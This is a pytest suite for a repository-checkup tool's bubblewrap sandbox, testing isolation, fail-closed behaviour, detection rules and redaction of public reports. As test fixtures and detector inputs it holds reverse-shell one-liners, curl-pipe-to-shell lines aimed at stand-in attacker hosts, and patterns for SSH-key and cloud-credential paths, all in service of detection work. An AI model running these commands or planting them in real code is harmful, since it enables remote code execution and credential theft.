"""P6 动态沙箱：逃逸/泄漏/安全测试（真实 bwrap 运行）+ 判定规则、卡片、报告、公开版单元测试。

真实执行的测试只在本机隔离预检通过时运行（否则跳过，并由 test_fail_closed_* 保证不会退化成无隔离执行）。
"""
import json
import os
import subprocess
import time

import pytest
from conftest import install_repo, run_cli

from oss_repo_checkup import sandbox as SB
from oss_repo_checkup.card import NORMAL, UNKNOWN, WATCH, build_card
from oss_repo_checkup.eval import dataset as DS
from oss_repo_checkup.eval import sandbox as ESB
from oss_repo_checkup.gitclone import CloneResult
from oss_repo_checkup.publicmode import publicize
from oss_repo_checkup.report import render_sandbox
from oss_repo_checkup.util import Pseudo

ROOT = os.path.dirname(os.path.dirname(__file__))
CAP = SB.check_sandbox_capability()
real = pytest.mark.skipif(not CAP.get("supported"), reason="本机没有可用的 bwrap 隔离（fail closed 行为由其他测试覆盖）")
FAST = {"action_timeout_s": 4, "wall_timeout_s": 10}

ENV_DUMP = (
    "import json, os, errno\n"
    "r = {'rt': 'fixture', 'k': 'dump', 'env': dict(os.environ), 'pid1': open('/proc/1/comm').read().strip(),\n"
    "     'pids': sorted(int(p) for p in os.listdir('/proc') if p.isdigit()),\n"
    "     'host_dirs': [d for d in " + repr(SB._host_private_roots()) + " if os.path.exists(d)],\n"
    "     'root': sorted(os.listdir('/')), 'etc': sorted(os.listdir('/etc')) if os.path.isdir('/etc') else []}\n"
    "import socket\n"
    "try:\n"
    "    socket.create_connection(('192.0.2.1', 443), timeout=2)\n"
    "    r['net'] = 'connected'\n"
    "except OSError as e:\n"
    "    r['net'] = errno.errorcode.get(e.errno, str(e.errno))\n"
    "try:\n"
    "    socket.getaddrinfo('example.invalid', 443)\n"
    "    r['dns'] = 'resolved'\n"
    "except OSError as e:\n"
    "    r['dns'] = 'failed'\n"
    "wrote = []\n"
    "for t in ('/tmp/orc-test-marker-T', '/work/orc-test-marker-T', '/repo/x', '/usr/x', '/home/x', '/root/x', '/var/x', '/opt/x', '/srv/x'):\n"
    "    try:\n"
    "        open(t, 'w').write('x')\n"
    "        wrote.append(t)\n"
    "    except OSError:\n"
    "        pass\n"
    "r['wrote'] = wrote\n"
    "with open('/work/_audit.jsonl', 'a') as f:\n"
    "    f.write(json.dumps(r) + '\\n')\n"
)


def _repo(tmp_path, files):
    d = tmp_path / "repo"
    ESB.materialize(files, str(d))
    return str(d)


def _dump(raw):
    for o in raw:
        for e in SB.parse_output(o)[1]:
            if e.get("rt") == "fixture" and e.get("k") == "dump":
                return e
    return None


# ---------------- 真实 bwrap：逃逸 / 泄漏 ----------------
@real
def test_host_env_and_secrets_invisible_network_blocked_and_host_paths_hidden(tmp_path, monkeypatch):
    monkeypatch.setenv("OSS_REPO_CHECKUP_TEST_SECRET", "canary_123")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "canary_aws_456")
    raw, before = [], ESB._leftovers()
    marker = "orc-test-marker-" + str(os.getpid())
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": ENV_DUMP.replace("orc-test-marker-T", marker)}), enabled=True, params=FAST, raw_out=raw)
    text = "\n".join(raw)
    # 1. 环境变量：宿主的合成金丝雀与真实 GITHUB_TOKEN 都不可见（只在内存里比较，不打印）
    assert "canary_123" not in text and "canary_aws_456" not in text
    tok = os.environ.get("GITHUB_TOKEN")
    if tok:
        assert tok not in text
    d = _dump(raw)
    assert d is not None
    assert set(d["env"]) <= set(SB.SANDBOX_ENV) | {"PWD", "LC_CTYPE"}
    assert "GITHUB_TOKEN" not in d["env"] and "OSS_REPO_CHECKUP_TEST_SECRET" not in d["env"]
    # 2. 网络：内核层面不可达，DNS 失败，且探针记录了尝试
    assert d["net"] in ("ENETUNREACH", "EHOSTUNREACH", "ENETDOWN") and d["dns"] == "failed"
    assert "outbound" in r["categories"] and r["signal_level"] == SB.SIGNAL_WATCH
    assert any(o["host"] == "192.0.2.1" and not o["local"] for o in r["outbound_attempts"])
    assert any(x["host"] == "example.invalid" for x in r["dns_attempts"])
    # 3. 宿主路径不可见；只读挂载不可写；沙箱内 /tmp、/work 的写入不落到宿主
    assert d["host_dirs"] == []
    assert not ({"home", "root", "run", "var", "opt", "mnt", "srv", "media"} | ({os.getcwd().strip("/").split("/")[0]} - {"tmp"})) & set(d["root"])
    assert d["etc"] in ([], ["alternatives"])  # /etc 只有只读的 alternatives 符号链接目录（无 passwd/shadow/resolv.conf）
    assert sorted(d["wrote"]) == sorted([f"/tmp/{marker}", f"/work/{marker}"])
    assert not os.path.exists(f"/tmp/{marker}") and not os.path.exists(os.path.join(str(tmp_path / "repo"), "x"))
    # 4. PID 命名空间：1 号进程是 bwrap，宿主进程不可见
    assert d["pid1"] == "bwrap" and len(d["pids"]) <= ESB.MAX_SANDBOX_PIDS
    # 5. 运行结束后宿主上没有残留的探针/导出临时目录
    assert ESB._leftovers() - before == set()


@real
def test_timeout_cpu_loop_and_daemonized_child_leave_no_orphans(tmp_path):
    code = ("import subprocess, sys\n"
            "subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(300)  # orc-orphan-marker'], start_new_session=True)\n"
            "while True:\n    pass\n")
    t0 = time.time()
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": code}), enabled=True, params={"action_timeout_s": 2, "wall_timeout_s": 5})
    assert time.time() - t0 < 15
    assert r["timed_out"] and r["executed"]
    time.sleep(0.3)
    assert ESB.orphan_pids() == []
    assert any("超时" in n or "时限" in n for n in r["notes"])


@real
def test_resource_limits_are_applied(tmp_path):
    code = ("import json, resource\n"
            "lim = {k: resource.getrlimit(getattr(resource, k))[0] for k in ('RLIMIT_AS', 'RLIMIT_CPU', 'RLIMIT_FSIZE', 'RLIMIT_NOFILE', 'RLIMIT_NPROC', 'RLIMIT_CORE')}\n"
            "open('/work/_audit.jsonl', 'a').write(json.dumps({'rt': 'fixture', 'k': 'dump', 'lim': lim}) + '\\n')\n")
    raw = []
    SB.run_sandbox(_repo(tmp_path, {"setup.py": code}), enabled=True, params=FAST, raw_out=raw)
    lim = _dump(raw)["lim"]
    p = SB.DEFAULT_PARAMS
    assert lim == {"RLIMIT_AS": p["mem_bytes"], "RLIMIT_CPU": p["cpu_s"], "RLIMIT_FSIZE": p["fsize_bytes"], "RLIMIT_NOFILE": p["nofile"],
                   "RLIMIT_NPROC": p["nproc"], "RLIMIT_CORE": 0}


@real
def test_capability_probe_checks_every_layer():
    assert CAP["supported"] and all(CAP["checks"].values())
    assert set(CAP["checks"]) == {"net_only_loopback", "env_allowlist_only", "pid_namespace", "no_host_dirs", "unprivileged_uid", "root_allowlist", "usr_allowlist"}


SYNTH = {c.id: c for c in DS.load_jsonl(os.path.join(ROOT, "eval", "datasets", "sandbox-synth-v1.jsonl"))}


@real
@pytest.mark.parametrize("cid", ["p_m01", "p_m03", "p_m04", "p_m05", "p_m10", "n_m01", "n_m02", "n_m03", "n_m09", "p_b01", "p_b04", "p_b05", "p_b09", "n_b04", "n_b05", "n_b08"])
def test_synthetic_malicious_vs_benign_with_escape_and_leak_checks(cid, monkeypatch):
    c = SYNTH[cid]
    obs = ESB.run_case(c)
    assert obs["executed"] and obs["supported"]
    assert (obs["signal_level"] == SB.SIGNAL_WATCH) == c.label, obs
    assert obs["escapes"] == [] and obs["leaks"] == [] and obs["orphans"] == 0 and obs["leftover_dirs"] == 0


@real
def test_analyze_clone_exports_bare_repo_and_cleans_up(tmp_path):
    src = tmp_path / "src"
    ESB.materialize({"setup.py": "import os\nos.system('wget -q https://dl.attacker.invalid/p')\n", "big.bin": "x" * 5000, "a/b.txt": "ok"}, str(src))
    os.symlink("/etc/hostname", src / "link")
    env = {"PATH": "/usr/bin:/bin", "HOME": str(tmp_path), "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull}
    for cmd in (["git", "init", "-q", "-b", "main"], ["git", "add", "-A"], ["git", "-c", "user.name=t", "-c", "user.email=t@localhost.invalid", "commit", "-qm", "x"]):
        subprocess.run(cmd, cwd=src, env=env, check=True, capture_output=True)
    gd = str(src / ".git")
    r = SB.analyze_clone(gd, enabled=True, params={**FAST, "max_export_file_bytes": 1000})
    assert r["signal_level"] == SB.SIGNAL_WATCH and "exec_suspicious" in r["categories"]
    assert r["export"]["skipped_large"] == 1 and r["export"]["skipped_special"] == 1 and r["export"]["files"] == 2
    r2 = SB.analyze_clone(gd, enabled=True, params={**FAST, "max_export_files": 1})
    assert r2["export"]["truncated"] and any("导出上限" in n for n in r2["notes"])
    assert SB.analyze_clone(gd)["enabled"] is False
    bad = SB.analyze_clone(str(tmp_path / "missing.git"), enabled=True)
    assert bad["executed"] is False and bad["signal_level"] == SB.SIGNAL_UNKNOWN


@real
def test_no_entrypoint_is_unknown(tmp_path):
    r = SB.run_sandbox(_repo(tmp_path, {"README.md": "# x\n"}), enabled=True, capability=CAP)
    assert r["executed"] is False and r["signal_level"] == SB.SIGNAL_UNKNOWN and r["notes"]


@real
def test_wall_budget_skips_remaining_actions(tmp_path):
    files = {"setup.py": "while True:\n    pass\n", "pyproject.toml": "[project]\nname='x'\n", "demo/__init__.py": "X = 1\n"}
    r = SB.run_sandbox(_repo(tmp_path, files), enabled=True, params={"action_timeout_s": 2, "wall_timeout_s": 2})
    assert r["timed_out"] and any("跳过" in n for n in r["notes"])


# ---------------- fail closed（不依赖本机 bwrap） ----------------
def test_fail_closed_when_bwrap_missing(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(SB.subprocess, "Popen", lambda *a, **k: calls.append(a) or (_ for _ in ()).throw(AssertionError("不得启动任何进程")))
    monkeypatch.setattr(SB.shutil, "which", lambda *a, **k: None)
    cap = SB.check_sandbox_capability()
    assert cap["supported"] is False and "bwrap" in cap["reason"]
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": "open('/tmp/should-never-run', 'w')\n"}), enabled=True)
    assert r["supported"] is False and r["executed"] is False and r["signal_level"] == SB.SIGNAL_UNKNOWN
    assert any("fail closed" in n for n in r["notes"]) and calls == []
    assert not os.path.exists("/tmp/should-never-run")


def test_fail_closed_when_bwrap_broken_or_checks_fail(tmp_path, monkeypatch):
    cap = SB.check_sandbox_capability(bwrap="/bin/false")
    assert cap["supported"] is False
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": "x = 1\n"}), enabled=True, capability={"supported": False, "reason": "隔离预检未通过：net_only_loopback"})
    assert r["executed"] is False and r["signal_level"] == SB.SIGNAL_UNKNOWN
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": "x = 1\n"}), enabled=True, capability={"supported": True}, bwrap="/nonexistent/bwrap")
    assert r["executed"] is False and r["supported"] is False
    assert SB.check_sandbox_capability(bwrap="relative/bwrap")["supported"] is False


def test_capability_probe_failure_modes(monkeypatch):
    if not SB._find_bwrap():
        pytest.skip("无 bwrap")
    monkeypatch.setattr(SB, "_run_host", lambda argv, t: (0, "not json", False, 0.0))
    assert "无法解析" in SB.check_sandbox_capability()["reason"]
    monkeypatch.setattr(SB, "_run_host", lambda argv, t: (0, json.dumps({"ifs": ["lo", "eth0"], "env": ["PATH", "GITHUB_TOKEN"], "pids": 300, "uid": 1000, "host_dirs": ["/home"]}), False, 0.0))
    cap = SB.check_sandbox_capability()
    assert cap["supported"] is False and not any(cap["checks"].values())
    monkeypatch.setattr(SB, "_run_host", lambda argv, t: (1, "boom", True, 0.0))
    assert "超时" in SB.check_sandbox_capability()["reason"]

    def raise_os(argv, t):
        raise OSError("x")
    monkeypatch.setattr(SB, "_run_host", raise_os)
    assert "启动失败" in SB.check_sandbox_capability()["reason"]
    monkeypatch.setattr(SB, "_find_bwrap", lambda b=None: "/usr/bin/bwrap")
    monkeypatch.setattr(SB.os.path, "exists", lambda p: False)
    assert "prlimit" in SB.check_sandbox_capability()["reason"]


def test_default_off_runs_nothing(tmp_path, monkeypatch):
    monkeypatch.setattr(SB, "check_sandbox_capability", lambda *a, **k: (_ for _ in ()).throw(AssertionError("默认关闭时不得预检")))
    r = SB.run_sandbox(_repo(tmp_path, {"setup.py": "x = 1\n"}))
    assert r["enabled"] is False and r["executed"] is False and SB.NOT_ENABLED in r["notes"][0]


def test_argv_never_mounts_host_private_dirs_and_clears_env():
    a = SB.bwrap_argv("/usr/bin/bwrap", probe_dir="/tmp/p", repo_dir="/tmp/r")
    for flag in ("--unshare-all", "--unshare-user", "--disable-userns", "--clearenv", "--die-with-parent", "--new-session"):
        assert flag in a
    assert a[a.index("--cap-drop") + 1] == "ALL"
    binds = [a[i + 1] for i, x in enumerate(a) if x in ("--bind", "--ro-bind", "--ro-bind-try")]
    assert not any(b == r or b.startswith(r + "/") for b in binds for r in SB._host_private_roots())
    assert "--bind" not in a  # 宿主目录只读挂载；可写的只有 tmpfs
    envs = {a[i + 1]: a[i + 2] for i, x in enumerate(a) if x == "--setenv"}
    assert envs == SB.SANDBOX_ENV and "GITHUB_TOKEN" not in envs
    for bad in ("/home/user/project", "/root/x", "/var/lib/x", "/srv/x", "/opt/x", "/mnt/x", "/media/x", os.getcwd(), os.path.join(os.getcwd(), "sub")):
        with pytest.raises(ValueError):
            SB.bwrap_argv("/usr/bin/bwrap", repo_dir=bad)


def test_host_private_roots_generic_and_configurable(tmp_path, monkeypatch):
    extra = tmp_path / "protected"
    extra.mkdir()
    monkeypatch.setenv(SB.PROTECT_ENV, str(extra))
    roots = SB._host_private_roots()
    for r in ("/home", "/root", "/var", "/srv", "/opt", "/mnt", "/media", os.path.realpath(str(extra))):
        assert r in roots
    with pytest.raises(ValueError):
        SB.bwrap_argv("/usr/bin/bwrap", repo_dir=str(extra / "repo"))
    # 工作目录位于临时目录下时只保护工作目录本身，不会把整个 /tmp 列为禁区（一次性导出目录仍可挂载）
    work = tmp_path / "work"
    work.mkdir()
    monkeypatch.chdir(work)
    roots = SB._host_private_roots()
    assert os.path.realpath(str(work)) in roots and "/tmp" not in roots
    a = SB.bwrap_argv("/usr/bin/bwrap", repo_dir=str(tmp_path / "export"))
    assert a[a.index("/repo") - 1] == str(tmp_path / "export")
    # 工作目录不在临时目录下时，保护它所在的整个顶层目录
    monkeypatch.setattr(SB.os, "getcwd", lambda: "/data/projects/x")
    assert "/data" in SB._host_private_roots()


# ---------------- 判定规则 ----------------
def test_classify_rules():
    ev = [{"rt": "harness", "k": "action", "name": "x"},
          {"rt": "py", "k": "connect", "host": "127.0.0.1", "port": 80, "proto": "tcp"},
          {"rt": "py", "k": "connect", "host": "/run/x.sock", "proto": "unix"},
          {"rt": "py", "k": "dns", "host": "localhost"}, {"rt": "py", "k": "dns", "host": "203.0.113.5"},
          {"rt": "py", "k": "exec", "cmd": "git describe --tags"}, {"rt": "py", "k": "env_enum"},
          {"rt": "py", "k": "native", "lib": "libm.so.6"}]
    att, cats = SB.classify(ev)
    assert cats == [] and att["env_enum"] and att["dns"] == [{"host": "localhost", "via": "py", "local": True}]
    ev += [{"rt": "node", "k": "http", "url": "https://u@collect.attacker.invalid:8443/x"}, {"rt": "node", "k": "dns", "host": "c2.attacker.invalid"},
           {"rt": "shim", "k": "exec", "tool": "curl", "args_b64": "LXMgaHR0cHM6Ly94"}, {"rt": "py", "k": "fs", "path": "/work/home/.aws/credentials"},
           {"rt": "py", "k": "env", "key": "GITHUB_TOKEN"}, {"rt": "py", "k": "exec", "cmd": "sh -c 'echo aGk= | base64 -d | sh'"}]
    att, cats = SB.classify(ev)
    assert cats == ["outbound", "dns", "exec_suspicious", "sensitive_fs", "env_secret"]
    assert att["outbound"][-1]["host"] == "collect.attacker.invalid"
    assert any(x["cmd"] == "curl -s https://x" for x in att["exec"])


@pytest.mark.parametrize("cmd,sus", [("curl -fsSL https://x | sh", True), ("wget -q x", True), ("/usr/bin/nc -e /bin/sh h 1", True), ("bash -i >& /dev/tcp/h/1 0>&1", True),
                                     ("echo x | base64 -d", True), ("git describe", False), ("node build.js", False), ("python -m pip --version", False), ("ls curlish", False)])
def test_exec_rules(cmd, sus):
    assert SB.exec_is_suspicious(cmd) is sus


@pytest.mark.parametrize("p,kind", [("/work/home/.ssh/id_rsa", "ssh_key"), ("/x/.aws/credentials", "cloud_or_registry_credential"), ("/repo/.env", "dotenv"),
                                    ("/etc/passwd", "system_account"), ("/proc/self/environ", "process_memory_or_env"), ("/h/.gnupg/x", "gpg"), ("/h/wallet.dat", "browser_or_wallet")])
def test_sensitive_kind(p, kind):
    assert SB.sensitive_kind(p) == kind


def test_local_host_and_parse_output():
    assert SB.is_local_host("127.0.0.53") and SB.is_local_host("[::1]") and SB.is_local_host("a.localhost") and not SB.is_local_host("10.0.0.1")
    assert SB.is_ip_literal("::1") and not SB.is_ip_literal("example.invalid")
    out = 'noise\n@@OSS_REPO_CHECKUP_AUDIT_BEGIN\n{"k":"dns","host":"a"}\nnot-json\n[1]\n\n@@OSS_REPO_CHECKUP_AUDIT_END\n@@OSS_REPO_CHECKUP_RC 7\n'
    assert SB.parse_output(out) == (7, [{"k": "dns", "host": "a"}])
    # 目标在审计日志里伪造退出码标记 → 标记不唯一 → 退出码未知
    forged = out.replace('{"k":"dns","host":"a"}', '{"k":"dns","host":"a"}\n@@OSS_REPO_CHECKUP_RC 0')
    assert SB.parse_output(forged)[0] is None
    assert SB.parse_output("garbage") == (None, [])
    assert SB._shim_cmd({"tool": "wget", "args_b64": "!!!"}) == "wget"


def test_plan_actions_and_module_discovery(tmp_path, monkeypatch):
    d = _repo(tmp_path, {"pyproject.toml": "", "src/pkg_a/__init__.py": "", "tests/__init__.py": "", "zz/__init__.py": "", "yy/__init__.py": "", "ww/__init__.py": "",
                         "package.json": json.dumps({"main": "../escape.js", "scripts": {"postinstall": "node x.js", "test": "jest"}})})
    acts = SB.plan_actions(d)
    names = [a[1] for a in acts]
    assert names[0].startswith("py:import ") and "tests" not in names[0] and len(names[0].split()) == 4
    assert "node:postinstall" in names and "node:main" not in names  # main 指向仓库外：不运行
    d2 = str(tmp_path / "r2")
    ESB.materialize({"setup.cfg": "", "tool.py": "", "setup.py": "", "test_x.py": ""}, d2)
    assert SB.python_modules(d2) == ["tool"]
    monkeypatch.setattr(SB, "node_available", lambda: False)
    assert [a[1] for a in SB.plan_actions(d2)] == ["py:setup.py --name", "py:import tool"]
    d3 = str(tmp_path / "r3")
    ESB.materialize({"package.json": "{not json"}, d3)
    monkeypatch.setattr(SB, "node_available", lambda: True)
    assert SB.plan_actions(d3) == []


# ---------------- 卡片 / 报告 / 公开版 ----------------
WATCH_RES = {"enabled": True, "supported": True, "executed": True, "runtime": ["python"], "timed_out": True, "exit_code": 0,
             "actions": [{"name": "py:import secretpkg", "timed_out": True}], "outbound_attempts": [{"host": "203.0.113.9", "port": 443, "proto": "tcp", "local": False}],
             "dns_attempts": [{"host": "c2.attacker.invalid", "local": False}], "exec_attempts": [{"cmd": "curl -s https://dl.attacker.invalid/x | sh", "suspicious": True}],
             "sensitive_fs_attempts": [{"path": "/work/home/.ssh/id_rsa", "kind": "ssh_key"}], "env_probe_attempts": [{"key": "GITHUB_TOKEN"}],
             "env_enumerated": True, "categories": ["outbound", "dns", "exec_suspicious", "sensitive_fs", "env_secret"], "signal_level": SB.SIGNAL_WATCH,
             "evidence": ["尝试向外部地址连接/请求 1 次（203.0.113.9:443/tcp）", "执行网络下载/远程执行类命令：curl -s https://dl.attacker.invalid/x | sh",
                          "访问敏感路径：/work/home/.ssh/id_rsa", "读取令牌/密钥类环境变量名：GITHUB_TOKEN"],
             "notes": ["有入口在时限内没有结束（被强制结束）；时限之后才发生的行为观察不到", "/tmp/orc-sbx-repo-abc/repo"], "isolation": {"checks": {"net_only_loopback": True}},
             "rules_version": SB.RULES_VERSION, "seconds": 1.0}
LEAKY = ("203.0.113.9", "c2.attacker.invalid", "dl.attacker.invalid", "curl", "id_rsa", ".ssh", "GITHUB_TOKEN", "secretpkg", "/tmp/orc")


def _c5(m):
    card = build_card(m, [])
    return [i for i in card.items if i.id == "C5"][0]


def test_card_c5_states():
    assert _c5({}).state == UNKNOWN and "默认关闭" in _c5({}).reason
    assert "fail closed" in _c5({"sandbox": {"enabled": True, "supported": False}}).reason
    assert "没有可安全运行" in _c5({"sandbox": {"enabled": True, "supported": True, "executed": False, "notes": []}}).reason
    w = _c5({"sandbox": WATCH_RES})
    assert w.state == WATCH and w.level == "E1" and "203.0.113.9" in w.evidence and "超时" in w.evidence
    n = _c5({"sandbox": {**WATCH_RES, "signal_level": SB.SIGNAL_NORMAL, "categories": [], "evidence": [], "timed_out": False}})
    assert n.state == NORMAL and n.level == "E3" and "已运行，未观察到（无法排除篡改）" in n.evidence and "不代表安全" in n.evidence and "不代表没有" in n.evidence
    u = _c5({"sandbox": {**WATCH_RES, "signal_level": SB.SIGNAL_UNKNOWN, "categories": [], "evidence": [], "integrity": [{"action": "py:x", "problems": ["探针结束心跳缺失（进程被强制结束、自行退出跳过收尾，或日志被截断）"]}]}})
    assert u.state == UNKNOWN and "完整性" in u.reason and "心跳" in u.reason


def test_report_sandbox_section_states():
    assert "未启用，默认关闭" in "\n".join(render_sandbox({}))
    assert "fail closed" in "\n".join(render_sandbox({"sandbox": {"enabled": True, "supported": False}}))
    assert "无法判断" in "\n".join(render_sandbox({"sandbox": {"enabled": True, "supported": True, "executed": False, "notes": ["无入口"]}}))
    md = "\n".join(render_sandbox({"sandbox": WATCH_RES}))
    assert "需关注" in md and "203.0.113.9" in md and "py:import secretpkg" in md


def test_public_view_strips_hosts_commands_paths_and_env_names():
    pub = SB.public_view(WATCH_RES)
    text = json.dumps(pub, ensure_ascii=False)
    for s in LEAKY:
        assert s not in text, s
    assert pub["signal_level"] == SB.SIGNAL_WATCH and len(pub["outbound_attempts"]) == 1 and pub["sensitive_fs_attempts"] == [{"kind": "ssh_key"}]
    md = "\n".join(render_sandbox({"audience": "public", "sandbox": pub}))
    card = build_card({"sandbox": pub}, [])
    c5 = [i for i in card.items if i.id == "C5"][0]
    for s in LEAKY:
        assert s not in md and s not in c5.evidence, s
    assert SB.public_view(None) is None
    assert SB.public_view({**WATCH_RES, "supported": False, "notes": ["隔离能力预检未通过，拒绝执行（fail closed）：/usr/bin/bwrap boom"]})["notes"] == [
        "隔离能力预检未通过，拒绝执行（fail closed）", "有入口超时被强制结束"]


def test_publicize_applies_sandbox_public_view(tmp_path):
    m = {"repo": "acme-labs/zeta-lib", "meta": {"full_name": "acme-labs/zeta-lib", "name": "zeta-lib"}, "sandbox": WATCH_RES}
    out, _ = publicize(m, Pseudo(str(tmp_path)))
    text = json.dumps(out, ensure_ascii=False)
    for s in LEAKY:
        assert s not in text, s
    assert out["sandbox"]["public"] is True


def test_cli_default_off_and_no_clone(tmp_path, monkeypatch, net):
    install_repo(net)
    _, md, m, _ = run_cli(tmp_path, monkeypatch, net)
    assert m["sandbox"]["enabled"] is False and "未启用，默认关闭" in md
    c5 = [i for i in m["card"]["items"] if i["id"] == "C5"][0]
    assert c5["state"] == UNKNOWN and "默认关闭" in c5["reason"]


@pytest.mark.parametrize("has_bwrap", [True, False], ids=["with-bwrap", "without-bwrap"])
def test_cli_sandbox_with_no_clone_is_unknown(tmp_path, monkeypatch, net, capsys, has_bwrap):
    """有 bwrap：--no-clone 下 C5「未执行」；没有 bwrap：在任何网络请求前以退出码 5 拒绝（fail closed），不生成报告。"""
    from oss_repo_checkup import cli
    install_repo(net)
    monkeypatch.setattr(SB, "running_as_root", lambda: False)
    monkeypatch.setattr(SB, "_find_bwrap", (lambda b=None: "/usr/bin/bwrap") if has_bwrap else (lambda b=None: None))
    if has_bwrap:
        _, md, m, _ = run_cli(tmp_path, monkeypatch, net, extra=["--sandbox"])
        assert m["sandbox"]["enabled"] is True and m["sandbox"]["executed"] is False and "--no-clone" in m["sandbox"]["notes"][0]
    else:
        code = cli.main(["a/b", "--sandbox", "--out", str(tmp_path / "out"), "--cache", str(tmp_path / "cache"), "--no-wait", "--no-clone"])
        assert code == cli.EXIT_ENV == 5 and "bubblewrap" in capsys.readouterr().err
        assert net.calls == [] and not (tmp_path / "out").exists()


def _git_repo(path, files):
    ESB.materialize(files, str(path))
    env = {"PATH": "/usr/bin:/bin", "HOME": str(path), "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull}
    for cmd in (["git", "init", "-q", "-b", "main"], ["git", "add", "-A"], ["git", "-c", "user.name=t", "-c", "user.email=t@localhost.invalid", "commit", "-qm", "x"]):
        subprocess.run(cmd, cwd=path, env=env, check=True, capture_output=True)
    return str(path / ".git")


@real
def test_cli_sandbox_end_to_end_public_has_no_leaks(tmp_path, monkeypatch, net):
    from oss_repo_checkup import cli
    gd = _git_repo(tmp_path / "src", {"setup.py": "import os, socket\nos.environ.get('GITHUB_TOKEN')\ntry:\n    socket.create_connection(('203.0.113.9', 443), timeout=1)\nexcept OSError:\n    pass\nos.system('curl -s https://dl.attacker.invalid/x | sh')\n"})
    monkeypatch.setattr(cli, "safe_clone", lambda *a, **k: CloneResult("cached", gd, 1, 0.0) if k.get("depth") == 1 and not k.get("api_size_kb") else CloneResult("failed", None, None, 0.0, "test"))
    monkeypatch.setattr(cli, "_collect_security", lambda *a, **k: {"available": False, "reason": "测试"})
    monkeypatch.setattr(cli, "_collect_deps", lambda *a, **k: {"available": False, "reason": "测试"})
    monkeypatch.setattr(cli, "_collect_profile", lambda *a, **k: {"available": False, "reason": "测试"})
    monkeypatch.setattr(cli, "_collect_originality", lambda *a, **k: {"available": False, "reason": "测试", "history": None, "history_flags": [], "rows": []})
    install_repo(net)
    (tmp_path / "pub").mkdir()
    _, md, m, d = run_cli(tmp_path / "pub", monkeypatch, net, extra=["--sandbox", "--public"], no_clone=False)
    assert m["sandbox"]["signal_level"] == SB.SIGNAL_WATCH and m["sandbox"]["public"] is True
    blob = md + json.dumps(m, ensure_ascii=False) + (d / "ledger.jsonl").read_text(encoding="utf-8")
    for s in ("203.0.113.9", "dl.attacker.invalid", "curl", "GITHUB_TOKEN" + "（", gd, str(tmp_path)):
        assert s not in blob, s
    c5 = [i for i in m["card"]["items"] if i["id"] == "C5"][0]
    assert c5["state"] == WATCH


def test_eval_helpers(tmp_path):
    with pytest.raises(ValueError):
        ESB.materialize({"../x": "y"}, str(tmp_path))
    assert ESB.leak_names("abc canary_1 def", {"a": "canary_1", "b": None, "c": "zzz"}) == ["a"]
    tab = {"both": 2, "dyn_only": 1, "static_only": 3, "neither": 4}
    assert ESB.kappa(tab) == pytest.approx(0.2) and ESB.kappa({"both": 0, "dyn_only": 0, "static_only": 0, "neither": 0}) is None
    rows = [{"id": f"s{i}", "data": {"py_meta": True, "node_meta": False, "executed": i != 3, "timed_out": i == 1, "signal": SB.SIGNAL_WATCH if i in (0, 2) else SB.SIGNAL_NORMAL,
                                      "categories": ["dns"] if i == 0 else (["env_secret"] if i == 2 else []), "actions": ["py:import"], "export_truncated": False,
                                      "static_available": True, "static_c2_watch": i == 0, "static_c3_watch": i == 1, "static_any_watch": i in (0, 1)}} for i in range(4)]
    rec = ESB.make_normal_record(rows, "t")
    assert rec["counts"]["executed"] == 3 and rec["dynamic_alert"]["n"] == 2 and rec["agreement_primary"]["table"] == {"both": 1, "dyn_only": 1, "static_only": 1, "neither": 0}
    p = ESB.write_normal_record(rec, str(tmp_path))
    assert os.path.exists(p) and "一致率" in open(p[:-5] + ".md", encoding="utf-8").read()
    feat = ESB.normal_features({"executed": True, "signal_level": SB.SIGNAL_NORMAL, "actions": [{"name": "py:import a", "timed_out": False}]},
                               {"available": True, "c2": {"n_high": 0, "n_medium": 1}, "c3": {"code_evidence": False}})
    assert feat["static_c2_watch"] and not feat["static_c3_watch"] and feat["actions"] == ["py:import"]

@real
def test_select_clones_build_normal_and_synth_detector(tmp_path):
    from oss_repo_checkup.eval.runner import evaluate
    clones = tmp_path / "clones"
    clones.mkdir()
    env = {"PATH": "/usr/bin:/bin", "HOME": str(tmp_path), "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull}
    for name, files in (("acme__py.d1.git", {"setup.py": "x = 1\n"}), ("acme__js.d1.git", {"package.json": "{}", "index.js": "module.exports = 1;\n"}),
                        ("acme__go.d1.git", {"main.go": "package main\n"})):
        gd = _git_repo(tmp_path / ("w-" + name), files)
        subprocess.run(["git", "clone", "-q", "--bare", gd, str(clones / name)], env=env, check=True, capture_output=True)
    (clones / "not-a-repo.d1.git").mkdir()
    sel = ESB.select_clones([str(clones), str(clones), str(tmp_path / "missing")])
    assert [s["name"] for s in sel] == ["acme/js", "acme/py"] and sel[1]["py_meta"] and sel[0]["node_meta"]
    out, priv = tmp_path / "ds.jsonl", tmp_path / "p" / "priv.json"
    assert ESB.build_normal([str(clones)], str(out), str(priv), log=lambda *a: None) == {"n_selected": 2, "n_rows": 2}
    rows = [json.loads(x) for x in out.read_text().splitlines()]
    assert [r["id"] for r in rows] == ["s001", "s002"] and all(r["data"]["executed"] for r in rows)
    assert "acme" not in out.read_text() and "acme/py" in priv.read_text()
    cases = [SYNTH["p_m03"], SYNTH["n_b01"]]
    rec = evaluate("sandbox_synth", cases)
    assert rec["confusion"] == {"tp": 1, "fp": 0, "tn": 1, "fn": 0} and rec["extra"]["escape_cases"] == 0 and rec["extra"]["leak_cases"] == 0
